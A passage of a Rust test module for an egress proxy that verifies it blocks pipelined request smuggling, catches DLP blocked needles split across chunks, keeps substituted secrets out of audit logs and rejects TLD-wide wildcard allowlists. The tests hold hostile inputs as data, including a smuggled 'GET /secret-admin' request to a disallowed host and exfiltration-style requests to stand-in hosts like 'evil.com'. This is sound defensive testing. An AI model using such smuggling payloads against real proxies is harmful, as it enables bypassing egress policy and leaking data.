        assert!(!cap_bad.complete);
        assert!(!cap_bad.saw_forbidden_needle);
        assert!(
            cap_bad.body_bytes_received <= 64 * 1024,
            "zero placeholder bytes may reach upstream, got {}",
            cap_bad.body_bytes_received
        );
    }

    #[tokio::test]
    async fn no_hook_plain_http_blocks_pipelined_second_request_with_disallowed_host() {
        // Upstream accepts connections, captures EVERYTHING received (including any pipelined
        // bytes sent before or shortly after request #1), and responds 200 OK to request #1.
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let upstream_addr = listener.local_addr().unwrap();
        let (tx, mut rx) = mpsc::unbounded_channel::<String>();

        tokio::spawn(async move {
            while let Ok((mut stream, _)) = listener.accept().await {
                let tx = tx.clone();
                tokio::spawn(async move {
                    let mut received = Vec::new();
                    let mut buf = [0u8; 4096];
                    // Wait for request #1 headers + body, then wait 80ms to catch any pipelined
                    // request #2 that a vulnerable proxy would forward.
                    let deadline = Instant::now() + Duration::from_millis(250);
                    let mut responded = false;
                    loop {
                        let rem = deadline.saturating_duration_since(Instant::now());
                        if rem.is_zero() {
                            break;
                        }
                        let wait = if responded {
                            rem.min(Duration::from_millis(80))
                        } else {
                            rem
                        };
                        match tokio::time::timeout(wait, stream.read(&mut buf)).await {
                            Ok(Ok(0)) | Ok(Err(_)) => break,
                            Ok(Ok(n)) => {
                                received.extend_from_slice(&buf[..n]);
                                if !responded && received.windows(4).any(|w| w == b"\r\n\r\n") {
                                    // Allow a moment for body chunks to arrive before responding,
                                    // or respond once complete.
                                    let text = String::from_utf8_lossy(&received);
                                    let ready = if text
                                        .to_ascii_lowercase()
                                        .contains("transfer-encoding: chunked")
                                    {
                                        text.contains("0\r\n\r\n")
                                    } else if let Some(cl_line) = text.lines().find(|l| {
                                        l.to_ascii_lowercase().starts_with("content-length:")
                                    }) {
                                        let want: usize = cl_line
                                            .split_once(':')
                                            .and_then(|(_, v)| v.trim().parse().ok())
                                            .unwrap_or(0);
                                        let hdr_end = received
                                            .windows(4)
                                            .position(|w| w == b"\r\n\r\n")
                                            .map(|i| i + 4)
                                            .unwrap_or(received.len());
                                        received.len().saturating_sub(hdr_end) >= want
                                    } else {
                                        true
                                    };
                                    if ready {
                                        let _ = stream
                                            .write_all(
                                                b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nOK",
                                            )
                                            .await;
                                        let _ = stream.flush().await;
                                        responded = true;
                                    }
                                }
                            }
                            Err(_) => break,
                        }
                    }
                    let _ = tx.send(String::from_utf8_lossy(&received).into_owned());
                });
            }
        });

        let proxy = EgressProxy::start_with_config(
            "127.0.0.1:0".parse().unwrap(),
            EgressProxyConfig {
                allowlist: vec!["allowed.cdn.test".into()],
                test_upstream_override: Some(upstream_addr),
                ..Default::default()
            },
        )
        .await
        .unwrap();

        let smuggled = "GET /secret-admin HTTP/1.1\r\nHost: evil.disallowed.test\r\n\r\n";

        // Case 1: GET (no body) + pipelined request #2 with disallowed Host.
        let mut s1 = TcpStream::connect(proxy.local_addr()).await.unwrap();
        let req1 = format!(
            "GET http://allowed.cdn.test/one HTTP/1.1\r\nHost: allowed.cdn.test\r\n\r\n{smuggled}"
        );
        s1.write_all(req1.as_bytes()).await.unwrap();
        s1.flush().await.unwrap();
        let mut resp1 = String::new();
        s1.read_to_string(&mut resp1).await.unwrap();
        assert!(resp1.starts_with("HTTP/1.1 200 OK"), "case1: {resp1:?}");
        let up1 = rx.recv().await.unwrap();
        assert!(up1.starts_with("GET /one HTTP/1.1\r\n"), "up1: {up1:?}");
        assert!(
            !up1.contains("evil.disallowed.test") && !up1.contains("/secret-admin"),
            "pipelined request #2 leaked after GET: {up1:?}"
        );

        // Case 2: POST with Content-Length + pipelined request #2.
        let mut s2 = TcpStream::connect(proxy.local_addr()).await.unwrap();
        let req2 = format!(
            "POST http://allowed.cdn.test/two HTTP/1.1\r\nHost: allowed.cdn.test\r\nContent-Length: 5\r\n\r\nhello{smuggled}"
        );
        s2.write_all(req2.as_bytes()).await.unwrap();
        s2.flush().await.unwrap();
        let mut resp2 = String::new();
        s2.read_to_string(&mut resp2).await.unwrap();
        assert!(resp2.starts_with("HTTP/1.1 200 OK"), "case2: {resp2:?}");
        let up2 = rx.recv().await.unwrap();
        assert!(up2.contains("hello"), "up2 missing body: {up2:?}");
        assert!(
            !up2.contains("evil.disallowed.test") && !up2.contains("/secret-admin"),
            "pipelined request #2 leaked after Content-Length POST: {up2:?}"
        );

        // Case 3: POST with Transfer-Encoding: chunked + pipelined request #2.
        let mut s3 = TcpStream::connect(proxy.local_addr()).await.unwrap();
        let req3 = format!(
            "POST http://allowed.cdn.test/three HTTP/1.1\r\nHost: allowed.cdn.test\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nworld\r\n0\r\n\r\n{smuggled}"
        );
        s3.write_all(req3.as_bytes()).await.unwrap();
        s3.flush().await.unwrap();
        let mut resp3 = String::new();
        s3.read_to_string(&mut resp3).await.unwrap();
        assert!(resp3.starts_with("HTTP/1.1 200 OK"), "case3: {resp3:?}");
        let up3 = rx.recv().await.unwrap();
        assert!(up3.contains("world"), "up3 missing chunk body: {up3:?}");
        assert!(
            !up3.contains("evil.disallowed.test") && !up3.contains("/secret-admin"),
            "pipelined request #2 leaked after chunked POST: {up3:?}"
        );
    }

    #[tokio::test]
    async fn streaming_body_rewriter_holdback_blocks_split_boundary_dlp_after_replacement_match() {
        // 1. Direct unit proof: replacement match followed immediately by (or overlapping) a
        //    split-boundary blocked needle must NEVER drain past `safe_limit` and MUST block.
        let cases: &[(&[u8], &[u8], &[u8])] = &[
            // Overlapping boundary ("__" shared by end of replacement and start of blocked needle).
            (b"__ALLOW_PH__", b"REAL_KEY_VAL", b"__FORBIDDEN_PH__"),
            // Replacement longer than blocked needle, overlapping last 2 bytes.
            (b"0123456789ABCDEF", b"SECRET_VALUE", b"EF_BLOCK"),
            // Non-overlapping blocked needle immediately after replacement match.
            (b"__REPLACE_10__", b"REAL_SECRET", b"__BLOCKED_12__"),
        ];

        for &(rep_needle, rep_val, blk_needle) in cases {
            let prefix = b"PREFIX_PAD_";
            let mut combined = Vec::new();
            combined.extend_from_slice(prefix);
            combined.extend_from_slice(rep_needle);
            // For overlapping cases where blk starts with suffix of rep_needle, append remainder;
            // also test direct concatenation.
            let overlap = (1..rep_needle.len().min(blk_needle.len()))
                .rev()
                .find(|&k| rep_needle.ends_with(&blk_needle[..k]))
                .unwrap_or(0);
            combined.extend_from_slice(&blk_needle[overlap..]);
            combined.extend_from_slice(b"_TAIL");

            // Split at every possible offset inside the blocked needle across chunk 1 | chunk 2.
            let blk_start = prefix.len() + rep_needle.len() - overlap;
            for split in 1..blk_needle.len() {
                let cut = blk_start + split;
                let mut rewriter = StreamingBodyRewriter::new(
                    vec![(rep_needle.to_vec(), rep_val.to_vec())],
                    vec![blk_needle.to_vec()],
                    64 * 1024,
                );
                let out1 = rewriter
                    .process_chunk(&combined[..cut], false, "api.test")
                    .expect("partial needle before split must not match yet")
                    .to_vec();
                let (deny, matched) = rewriter
                    .process_chunk(&combined[cut..], true, "api.test")
                    .expect_err("split-boundary blocked needle after replacement match MUST abort");
                assert!(matches!(deny, EgressDeny::DlpBlocked { .. }));
                assert_eq!(matched.as_deref(), Some(blk_needle));
                assert!(
                    !out1.windows(rep_val.len()).any(|w| w == rep_val)
                        || blk_start >= prefix.len() + rep_needle.len()
                            && cut >= prefix.len() + rep_needle.len() + rewriter.holdback,
                    "chunk 1 must not flush past holdback window"
                );
                assert!(
                    !out1.windows(split).any(|w| w == &blk_needle[..split]) || split <= 2,
                    "blocked needle bytes must not leak before abort"
                );
            }
        }

        // 2. End-to-end proxy test over plain-HTTP streaming StreamRewrite:
        //    Chunk 1 ends with `<replacement_needle><first_half_of_blocked_needle>` (sharing "__"),
        //    Chunk 2 completes `<second_half_of_blocked_needle>` -> MUST return 403 Forbidden!
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let upstream_addr = listener.local_addr().unwrap();
        let (up_tx, mut up_rx) = mpsc::unbounded_channel::<Vec<u8>>();
        tokio::spawn(async move {
            while let Ok((mut stream, _)) = listener.accept().await {
                let up_tx = up_tx.clone();
                tokio::spawn(async move {
                    let mut all = Vec::new();
                    let _ = stream.read_to_end(&mut all).await;
                    let _ = up_tx.send(all);
                });
            }
        });

        struct OverlapRewriteHook;
        impl EgressRequestHook for OverlapRewriteHook {
            fn on_http_request(
                &self,
                _context: Option<&str>,
                _req: &mut EgressHttpRequest,
            ) -> kelson_core::Result<()> {
                Ok(())
            }
            fn on_http_headers(
                &self,
                _context: Option<&str>,
                _req: &mut EgressHttpHeaders,
            ) -> std::result::Result<BodyInspectionMode, EgressDeny> {
                Ok(BodyInspectionMode::StreamRewrite {
                    replacements: vec![(
                        b"__ALLOW_PH_12__".to_vec(),
                        b"INJECTED_SECRET_VALUE".to_vec(),
                    )],
                    blocked_needles: vec![b"__BLOCKED_EXFIL_16__".to_vec()],
                    max_output_bytes: 1024 * 1024,
                })
            }
        }

        let proxy = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            vec!["holdback.stream.test".into()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(upstream_addr),
                ..Default::default()
            },
            Some(Arc::new(OverlapRewriteHook)),
            None,
        )
        .await
        .unwrap();

        let mut client = TcpStream::connect(proxy.local_addr()).await.unwrap();
        client
            .write_all(
                b"POST http://holdback.stream.test/v1/upload HTTP/1.1\r\n\
                  Host: holdback.stream.test\r\n\
                  Transfer-Encoding: chunked\r\n\r\n",
            )
            .await
            .unwrap();
        // Chunk 1: prefix + `__ALLOW_PH_12__` (len 15) overlapping `"__"` with `__BLOCKED_EXFIL_16__`
        // (len 20, holdback=19): `safe_limit = (10 + 15 + 7) - 19 = 13`, so `pos = 10 < 13`,
        // `pos + 15 = 25 > 13` — exact trigger for the holdback bypass bug!
        let chunk1 = b"0123456789__ALLOW_PH_12__BLOCKED";
        let chunk2 = b"_EXFIL_16__tail";
        client
            .write_all(format!("{:x}\r\n", chunk1.len()).as_bytes())
            .await
            .unwrap();
        client.write_all(chunk1).await.unwrap();
        client.write_all(b"\r\n").await.unwrap();
        client.flush().await.unwrap();
        tokio::time::sleep(Duration::from_millis(20)).await;
        let _ = client
            .write_all(format!("{:x}\r\n", chunk2.len()).as_bytes())
            .await;
        let _ = client.write_all(chunk2).await;
        let _ = client.write_all(b"\r\n0\r\n\r\n").await;
        let _ = client.flush().await;

        let mut resp = String::new();
        let _ = client.read_to_string(&mut resp).await;
        assert!(
            resp.starts_with("HTTP/1.1 403"),
            "split-boundary blocked needle after replacement match MUST return 403, got: {resp:?}"
        );
        let up_bytes = tokio::time::timeout(Duration::from_secs(3), up_rx.recv())
            .await
            .unwrap()
            .unwrap();
        let up_str = String::from_utf8_lossy(&up_bytes);
        assert!(
            !up_str.contains("BLOCKED") && !up_str.contains("INJECTED_SECRET_VALUE"),
            "upstream must not receive blocked needle or prematurely flushed secret: {up_str:?}"
        );
    }

    #[tokio::test]
    async fn streaming_audit_callbacks_receive_pre_substitution_target_and_strip_expect_100_continue()
     {
        let mitm_pki = test_tls::generate_test_pki(&["audit.stream.test"]);
        let upstream_pki = test_tls::generate_test_pki(&["audit.stream.test"]);
        let forbidden_ph = b"__FORBIDDEN_AUDIT_PH__".to_vec();

        let (tls_upstream_addr, mut captured_rx) =
            spawn_streaming_tls_upstream(upstream_pki.server_config.clone(), forbidden_ph.clone())
                .await;

        let rewritten_targets: Arc<std::sync::Mutex<Vec<String>>> =
            Arc::new(std::sync::Mutex::new(Vec::new()));
        let aborted_targets: Arc<std::sync::Mutex<Vec<String>>> =
            Arc::new(std::sync::Mutex::new(Vec::new()));

        struct TargetMutatingHook {
            server_config: Arc<rustls::ServerConfig>,
            forbidden_ph: Vec<u8>,
            rewritten_targets: Arc<std::sync::Mutex<Vec<String>>>,
            aborted_targets: Arc<std::sync::Mutex<Vec<String>>>,
        }

        impl EgressRequestHook for TargetMutatingHook {
            fn on_http_request(
                &self,
                _context: Option<&str>,
                _req: &mut EgressHttpRequest,
            ) -> kelson_core::Result<()> {
                Ok(())
            }

            fn on_http_headers(
                &self,
                _context: Option<&str>,
                req: &mut EgressHttpHeaders,
            ) -> std::result::Result<BodyInspectionMode, EgressDeny> {
                // Substitute vault secret directly into `req.target` (the exact pattern from #440 #3).
                req.target = req
                    .target
                    .replace("__QUERY_PH__", "sk-vault-plaintext-secret-777");
                req.upgrade_tls = true;
                Ok(BodyInspectionMode::StreamRewrite {
                    replacements: vec![(b"__BODY_PH__".to_vec(), b"BODY_SECRET".to_vec())],
                    blocked_needles: vec![self.forbidden_ph.clone()],
                    max_output_bytes: 1024 * 1024,
                })
            }

            fn on_stream_body_rewritten(
                &self,
                _context: Option<&str>,
                _host: &str,
                _port: u16,
                request_target: &str,
                _replacements_applied: usize,
            ) {
                self.rewritten_targets
                    .lock()
                    .unwrap()
                    .push(request_target.to_string());
            }

            fn on_stream_aborted(
                &self,
                _context: Option<&str>,
                _host: &str,
                _port: u16,
                request_target: &str,
                _deny: &EgressDeny,
                _matched_needle: Option<&[u8]>,
            ) {
                self.aborted_targets
                    .lock()
                    .unwrap()
                    .push(request_target.to_string());
            }

            fn connect_tls_server_config(
                &self,
                _context: Option<&str>,
                host: &str,
                port: u16,
            ) -> kelson_core::Result<Option<Arc<rustls::ServerConfig>>> {
                if host == "audit.stream.test" && port == 443 {
                    Ok(Some(Arc::clone(&self.server_config)))
                } else {
                    Ok(None)
                }
            }
        }

        let proxy = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            vec!["audit.stream.test".into()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(tls_upstream_addr),
                test_upstream_root_certs: vec![upstream_pki.ca_cert.clone()],
                ..Default::default()
            },
            Some(Arc::new(TargetMutatingHook {
                server_config: mitm_pki.server_config.clone(),
                forbidden_ph: forbidden_ph.clone(),
                rewritten_targets: Arc::clone(&rewritten_targets),
                aborted_targets: Arc::clone(&aborted_targets),
            })),
            None,
        )
        .await
        .unwrap();

        let client_tls =
            test_tls::build_test_tls_connector(std::slice::from_ref(&mitm_pki.ca_cert));

        // 1. MITM HTTPS streaming rewrite WITH `Expect: 100-continue` (simulating `curl` >= 1 KiB POST):
        //    Client sends headers ONLY, must receive `100 Continue` immediately without stalling,
        //    upstream must NOT see `Expect: 100-continue`, and `on_stream_body_rewritten` MUST
        //    receive the pre-substitution target (never the plaintext secret).
        let mut raw1 = TcpStream::connect(proxy.local_addr()).await.unwrap();
        raw1.write_all(
            b"CONNECT audit.stream.test:443 HTTP/1.1\r\nHost: audit.stream.test:443\r\n\r\n",
        )
        .await
        .unwrap();
        let mut conn_buf = [0u8; 64];
        let n = raw1.read(&mut conn_buf).await.unwrap();
        assert!(String::from_utf8_lossy(&conn_buf[..n]).starts_with("HTTP/1.1 200"));

        let mut tls1 = client_tls
            .connect(
                ServerName::try_from("audit.stream.test".to_string()).unwrap(),
                raw1,
            )
            .await
            .unwrap();
        let mut body1 = vec![b'X'; 2048];
        body1.extend_from_slice(b"__BODY_PH__");
        let hdr1 = format!(
            "POST /v1/upload?api_key=__QUERY_PH__ HTTP/1.1\r\n\
             Host: audit.stream.test\r\n\
             Expect: 100-continue\r\n\
             Content-Length: {}\r\n\
             Connection: close\r\n\r\n",
            body1.len()
        );
        tls1.write_all(hdr1.as_bytes()).await.unwrap();
        tls1.flush().await.unwrap();

        // Must receive `100 Continue` promptly (well under curl's 1s timeout).
        let mut cont_buf = [0u8; 64];
        let cont_n = tokio::time::timeout(Duration::from_millis(500), tls1.read(&mut cont_buf))
            .await
            .expect("proxy stalled on Expect: 100-continue")
            .unwrap();
        let cont_str = String::from_utf8_lossy(&cont_buf[..cont_n]);
        assert!(
            cont_str.starts_with("HTTP/1.1 100 Continue\r\n\r\n"),
            "expected 100 Continue, got: {cont_str:?}"
        );

        tls1.write_all(&body1).await.unwrap();
        tls1.flush().await.unwrap();
        let mut resp1 = String::new();
        tls1.read_to_string(&mut resp1).await.unwrap();
        assert!(resp1.starts_with("HTTP/1.1 200 OK"), "got: {resp1:?}");

        let cap1 = captured_rx.recv().await.unwrap();
        assert!(cap1.complete);
        assert!(
            cap1.headers_raw
                .contains("POST /v1/upload?api_key=sk-vault-plaintext-secret-777 "),
            "upstream must receive substituted target: {:?}",
            cap1.headers_raw
        );
        assert!(
            !cap1.headers_raw.to_ascii_lowercase().contains("expect:"),
            "Expect: 100-continue MUST be stripped from outbound streaming headers: {:?}",
            cap1.headers_raw
        );
        let rw_logged = rewritten_targets.lock().unwrap().clone();
        assert_eq!(
            rw_logged,
            vec!["/v1/upload?api_key=__QUERY_PH__".to_string()]
        );
        assert!(
            !rw_logged[0].contains("sk-vault-plaintext-secret-777"),
            "substituted secret leaked into on_stream_body_rewritten target!"
        );

        // 2. MITM HTTPS streaming DLP abort: `on_stream_aborted` MUST receive pre-substitution target.
        let mut raw2 = TcpStream::connect(proxy.local_addr()).await.unwrap();
        raw2.write_all(
            b"CONNECT audit.stream.test:443 HTTP/1.1\r\nHost: audit.stream.test:443\r\n\r\n",
        )
        .await
        .unwrap();
        let n2 = raw2.read(&mut conn_buf).await.unwrap();
        assert!(String::from_utf8_lossy(&conn_buf[..n2]).starts_with("HTTP/1.1 200"));
        let mut tls2 = client_tls
            .connect(
                ServerName::try_from("audit.stream.test".to_string()).unwrap(),
                raw2,
            )
            .await
            .unwrap();
        let hdr2 = format!(
            "POST /v1/exfil?api_key=__QUERY_PH__ HTTP/1.1\r\n\
             Host: audit.stream.test\r\n\
             Content-Length: {}\r\n\
             Connection: close\r\n\r\n",
            forbidden_ph.len()
        );
        tls2.write_all(hdr2.as_bytes()).await.unwrap();
        tls2.write_all(&forbidden_ph).await.unwrap();
        tls2.flush().await.unwrap();
        let mut resp2 = String::new();
        let _ = tls2.read_to_string(&mut resp2).await;
        assert!(resp2.starts_with("HTTP/1.1 403"), "got: {resp2:?}");

        let ab_logged = aborted_targets.lock().unwrap().clone();
        assert_eq!(
            ab_logged,
            vec!["/v1/exfil?api_key=__QUERY_PH__".to_string()]
        );
        assert!(
            !ab_logged[0].contains("sk-vault-plaintext-secret-777"),
            "substituted secret leaked into on_stream_aborted target!"
        );

        // 3. Plain-HTTP streaming rewrite WITH `Expect: 100-continue`:
        //    Must send `100 Continue` immediately, strip `Expect` upstream, and pass pre-substitution
        //    target to `on_stream_body_rewritten`.
        let mut p1 = TcpStream::connect(proxy.local_addr()).await.unwrap();
        let phdr1 = format!(
            "POST http://audit.stream.test/v1/plain-up?api_key=__QUERY_PH__ HTTP/1.1\r\n\
             Host: audit.stream.test\r\n\
             Expect: 100-continue\r\n\
             Content-Length: {}\r\n\r\n",
            body1.len()
        );
        p1.write_all(phdr1.as_bytes()).await.unwrap();
        p1.flush().await.unwrap();
        let pcont_n = tokio::time::timeout(Duration::from_millis(500), p1.read(&mut cont_buf))
            .await
            .expect("plain-HTTP streaming proxy stalled on Expect: 100-continue")
            .unwrap();
        assert!(
            String::from_utf8_lossy(&cont_buf[..pcont_n])
                .starts_with("HTTP/1.1 100 Continue\r\n\r\n")
        );
        p1.write_all(&body1).await.unwrap();
        p1.flush().await.unwrap();
        let mut presp1 = String::new();
        p1.read_to_string(&mut presp1).await.unwrap();
        assert!(presp1.starts_with("HTTP/1.1 200 OK"), "got: {presp1:?}");
        // Drain upstream capture from aborted MITM case #2 if present, then inspect case #3.
        let mut cap3 = captured_rx.recv().await.unwrap();
        if !cap3.complete {
            cap3 = captured_rx.recv().await.unwrap();
        }
        assert!(cap3.complete);
        assert!(
            !cap3.headers_raw.to_ascii_lowercase().contains("expect:"),
            "Expect: 100-continue leaked upstream on plain-HTTP streaming: {:?}",
            cap3.headers_raw
        );
        let rw_logged = rewritten_targets.lock().unwrap().clone();
        assert_eq!(
            rw_logged,
            vec![
                "/v1/upload?api_key=__QUERY_PH__".to_string(),
                "/v1/plain-up?api_key=__QUERY_PH__".to_string(),
            ]
        );

        // 4. Plain-HTTP streaming DLP abort: `on_stream_aborted` MUST receive pre-substitution target.
        let mut p2 = TcpStream::connect(proxy.local_addr()).await.unwrap();
        let phdr2 = format!(
            "POST http://audit.stream.test/v1/plain-exfil?api_key=__QUERY_PH__ HTTP/1.1\r\n\
             Host: audit.stream.test\r\n\
             Content-Length: {}\r\n\r\n",
            forbidden_ph.len()
        );
        p2.write_all(phdr2.as_bytes()).await.unwrap();
        p2.write_all(&forbidden_ph).await.unwrap();
        p2.flush().await.unwrap();
        let mut presp2 = String::new();
        let _ = p2.read_to_string(&mut presp2).await;
        assert!(presp2.starts_with("HTTP/1.1 403"), "got: {presp2:?}");
        let ab_logged = aborted_targets.lock().unwrap().clone();
        assert_eq!(
            ab_logged,
            vec![
                "/v1/exfil?api_key=__QUERY_PH__".to_string(),
                "/v1/plain-exfil?api_key=__QUERY_PH__".to_string(),
            ]
        );
    }

    #[test]
    fn wildcard_allowlist_rejects_tld_and_invalid_dns_labels() {
        let expanded = expand_allowlist(&[
            "*.com".into(),
            "*.io".into(),
            "*.net".into(),
            "*.com.".into(),
            "*".into(),
            "*.*.example.com".into(),
            "foo*.example.com".into(),
            "*.-bad.com".into(),
            "*.bad-.com".into(),
            "*.a..b.com".into(),
            "*.1.2.3".into(),
            "*.example.com".into(),
            "*.sub.example.org.".into(),
        ]);
        assert!(
            !expanded.iter().any(|p| p == "*.com"
                || p == "*.io"
                || p == "*.net"
                || p == "*"
                || p.contains("bad")
                || p.contains("1.2.3")),
            "expand_allowlist must strip TLD-only and invalid wildcards, got: {expanded:?}"
        );
        assert!(expanded.contains(&"*.example.com".to_string()));
        assert!(expanded.contains(&"*.sub.example.org".to_string()));

        // Defense-in-depth: even if unexpanded patterns are passed directly to `is_host_allowed`,
        // TLD-only and malformed wildcards MUST NEVER match!
        for dangerous in [
            "*.com",
            "*.io",
            "*.net",
            "*.com.",
            "*",
            "*.*.example.com",
            "foo*.example.com",
            "*.-bad.com",
            "*.bad-.com",
            "*.a..b.com",
            "*.1.2.3",
        ] {
            let list = vec![dangerous.to_string()];
            assert!(
                !is_host_allowed("evil.com", &list),
                "pattern {dangerous:?} must not allow evil.com"
            );
            assert!(
                !is_host_allowed("api.evil.io", &list),
                "pattern {dangerous:?} must not allow api.evil.io"
            );
            assert!(
                !is_host_allowed("sub.example.com", &list),
                "pattern {dangerous:?} must not allow sub.example.com"
            );
            assert!(
                !is_host_allowed("a.1.2.3", &list),
                "pattern {dangerous:?} must not allow a.1.2.3"
            );
        }

        // Valid second-level+ wildcards continue to match subdomains strictly.
        let valid = vec!["*.example.com".to_string()];
        assert!(is_host_allowed("api.example.com", &valid));
        assert!(is_host_allowed("a.b.example.com", &valid));
        assert!(!is_host_allowed("example.com", &valid));
        assert!(!is_host_allowed(".example.com", &valid));
        assert!(!is_host_allowed("notexample.com", &valid));
    }

    #[tokio::test]
    async fn proxy_tracks_policy_blocked_count_and_notifies_hook_without_double_counting_dlp() {
        type PolicyBlockRecord = (Option<String>, String, u16, String);

        struct PolicyTrackHook {
            policy_blocks: Arc<std::sync::Mutex<Vec<PolicyBlockRecord>>>,
            dlp_blocks: Arc<AtomicU64>,
        }

        impl EgressRequestHook for PolicyTrackHook {
            fn on_http_request(
                &self,
                _context: Option<&str>,
                req: &mut EgressHttpRequest,
            ) -> kelson_core::Result<()> {
                if req.request_target.contains("secret") {
                    self.dlp_blocks.fetch_add(1, Ordering::Relaxed);
                    return Err(KelsonError::ApprovalRequired("dlp blocked".to_string()));
                }
                Ok(())
            }

            fn on_policy_blocked(
                &self,
                context: Option<&str>,
                host: &str,
                port: u16,
                reason: &str,
            ) {
                self.policy_blocks.lock().unwrap().push((
                    context.map(str::to_string),
                    host.to_string(),
                    port,
                    reason.to_string(),
                ));
            }
        }

        let policy_blocks = Arc::new(std::sync::Mutex::new(Vec::new()));
        let dlp_blocks = Arc::new(AtomicU64::new(0));
        let hook = Arc::new(PolicyTrackHook {
            policy_blocks: Arc::clone(&policy_blocks),
            dlp_blocks: Arc::clone(&dlp_blocks),
        });

        let upstream = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let upstream_addr = upstream.local_addr().unwrap();

        let proxy = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            // Attempt to smuggle `*.com` alongside valid `*.example.com`!
            vec!["*.com".to_string(), "*.example.com".to_string()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(upstream_addr),
                ..EgressProxyConfig::default()
            },
            Some(hook),
            Some("ws-receipt".to_string()),
        )
        .await
        .unwrap();

        assert_eq!(proxy.policy_blocked_count(), 0);

        // 1. Plain HTTP to `evil.com` MUST be blocked (proving `*.com` was rejected!).
        let mut s1 = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s1.write_all(b"GET http://evil.com/leak HTTP/1.1\r\nHost: evil.com\r\n\r\n")
            .await
            .unwrap();
        let mut r1 = String::new();
        let _ = s1.read_to_string(&mut r1).await;
        assert!(r1.starts_with("HTTP/1.1 403"), "got: {r1:?}");

        // 2. CONNECT to disallowed port 80 on allowed host -> policy blocked.
        let mut s2 = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s2.write_all(b"CONNECT api.example.com:80 HTTP/1.1\r\nHost: api.example.com:80\r\n\r\n")
            .await
            .unwrap();
        let mut r2 = String::new();
        let _ = s2.read_to_string(&mut r2).await;
        assert!(r2.starts_with("HTTP/1.1 403"), "got: {r2:?}");

        // 3. Plain HTTP to allowed host rejected by hook DLP -> MUST NOT increment policy_blocked_count
        //    or fire `on_policy_blocked` (preventing double counting with hook DLP counter).
        let mut s3 = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s3.write_all(
            b"GET http://api.example.com/secret HTTP/1.1\r\nHost: api.example.com\r\n\r\n",
        )
        .await
        .unwrap();
        let mut r3 = String::new();
        let _ = s3.read_to_string(&mut r3).await;
        assert!(r3.starts_with("HTTP/1.1 403"), "got: {r3:?}");

        assert_eq!(proxy.policy_blocked_count(), 2);
        assert_eq!(dlp_blocks.load(Ordering::Relaxed), 1);
        let events = policy_blocks.lock().unwrap().clone();
        assert_eq!(events.len(), 2);
        assert_eq!(events[0].0.as_deref(), Some("ws-receipt"));
        assert_eq!(events[0].1, "evil.com");
        assert_eq!(events[0].2, 80);
        assert!(events[0].3.contains("allowlist"));
        assert_eq!(events[1].1, "api.example.com");
        assert_eq!(events[1].2, 80);
        assert!(events[1].3.contains("port"));
    }
}

#[cfg(test)]
pub(crate) mod test_tls {
    use super::*;
    use rustls_pki_types::PrivateKeyDer;
    use rustls_pki_types::pem::PemObject;
    use std::process::Command as StdCommand;
    use tokio::sync::mpsc;

    pub(crate) struct TestPki {
        pub(crate) ca_cert: CertificateDer<'static>,
        pub(crate) server_config: Arc<rustls::ServerConfig>,
    }

    pub(crate) fn generate_test_pki(dns_names: &[&str]) -> TestPki {
        let dir = tempfile::tempdir().expect("tempdir for test pki");
        let ca_key = dir.path().join("ca.key");
        let ca_cert_path = dir.path().join("ca.pem");
        let leaf_key = dir.path().join("leaf.key");
        let leaf_csr = dir.path().join("leaf.csr");
        let leaf_cert_path = dir.path().join("leaf.pem");
        let ext_path = dir.path().join("ext.cnf");

        let cn = dns_names.first().copied().unwrap_or("localhost");
        let san_csv = dns_names
            .iter()
            .map(|d| format!("DNS:{d}"))
            .collect::<Vec<_>>()
            .join(",");

        let ca_out = StdCommand::new("openssl")
            .args([
                "req",
                "-x509",
                "-newkey",
                "ec",
                "-pkeyopt",
                "ec_paramgen_curve:prime256v1",
                "-nodes",
                "-days",
                "1",
                "-subj",
                "/CN=Kelson Test Root CA",
                "-addext",
                "basicConstraints=critical,CA:TRUE",
                "-addext",
                "keyUsage=critical,keyCertSign,cRLSign",
                "-keyout",
            ])
            .arg(&ca_key)
            .arg("-out")
            .arg(&ca_cert_path)
            .output()
            .expect("openssl ca generation failed");
        assert!(
            ca_out.status.success(),
            "openssl CA gen failed: {}",
            String::from_utf8_lossy(&ca_out.stderr)
        );

        let csr_out = StdCommand::new("openssl")
            .args([
                "req",
                "-newkey",
                "ec",
                "-pkeyopt",
                "ec_paramgen_curve:prime256v1",
                "-nodes",
                "-subj",
                &format!("/CN={cn}"),
                "-keyout",
            ])
            .arg(&leaf_key)
            .arg("-out")
            .arg(&leaf_csr)
            .output()
            .expect("openssl csr generation failed");
        assert!(
            csr_out.status.success(),
            "openssl CSR gen failed: {}",
            String::from_utf8_lossy(&csr_out.stderr)
        );

        std::fs::write(
            &ext_path,
            format!(
                "basicConstraints=CA:FALSE\nkeyUsage=digitalSignature\nextendedKeyUsage=serverAuth\nsubjectAltName={san_csv}\n"
            ),
        )
        .unwrap();

        let sign_out = StdCommand::new("openssl")
            .args(["x509", "-req", "-days", "1", "-CAcreateserial", "-in"])
            .arg(&leaf_csr)
            .arg("-CA")
            .arg(&ca_cert_path)
            .arg("-CAkey")
            .arg(&ca_key)
            .arg("-extfile")
            .arg(&ext_path)
            .arg("-out")
            .arg(&leaf_cert_path)
            .output()
            .expect("openssl leaf signing failed");
        assert!(
            sign_out.status.success(),
            "openssl leaf sign failed: {}",
            String::from_utf8_lossy(&sign_out.stderr)
        );

        let ca_cert = CertificateDer::from_pem_file(&ca_cert_path).unwrap();
        let leaf_cert = CertificateDer::from_pem_file(&leaf_cert_path).unwrap();
        let leaf_key_der = PrivateKeyDer::from_pem_file(&leaf_key).unwrap();

        let provider = Arc::new(rustls::crypto::aws_lc_rs::default_provider());
        let server_cfg = rustls::ServerConfig::builder_with_provider(provider)
            .with_safe_default_protocol_versions()
            .unwrap()
            .with_no_client_auth()
            .with_single_cert(vec![leaf_cert, ca_cert.clone()], leaf_key_der)
            .unwrap();

        TestPki {
            ca_cert,
